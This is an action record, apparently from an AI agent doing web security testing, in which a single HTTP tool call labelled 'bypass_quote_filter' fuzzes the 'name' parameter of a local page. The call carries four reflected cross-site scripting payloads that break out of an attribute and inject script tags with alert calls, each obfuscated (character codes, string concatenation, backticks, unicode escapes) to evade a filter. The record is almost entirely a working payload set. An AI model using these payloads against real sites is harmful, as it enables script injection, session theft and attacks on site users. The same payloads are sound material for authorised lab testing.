# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":1200,"max-requests":4,"method":"GET","query":{"name":"{{params(p)}}"},"timeout":25,"url":"http://127.0.0.1:32924/page","variables":{"p":["\"\u003e\u003cscript\u003ealert(String.fromCharCode(88,83,83))\u003c/script\u003e","\"\u003e\u003cscript\u003ealert('XS'+'S')\u003c/script\u003e","\"\u003e\u003cscript\u003ealert(`XSS`)\u003c/script\u003e","\"\u003e\u003cscript\u003ealert('X\\u0053S')\u003c/script\u003e"]}},"identifier":"bypass_quote_filter"}
```

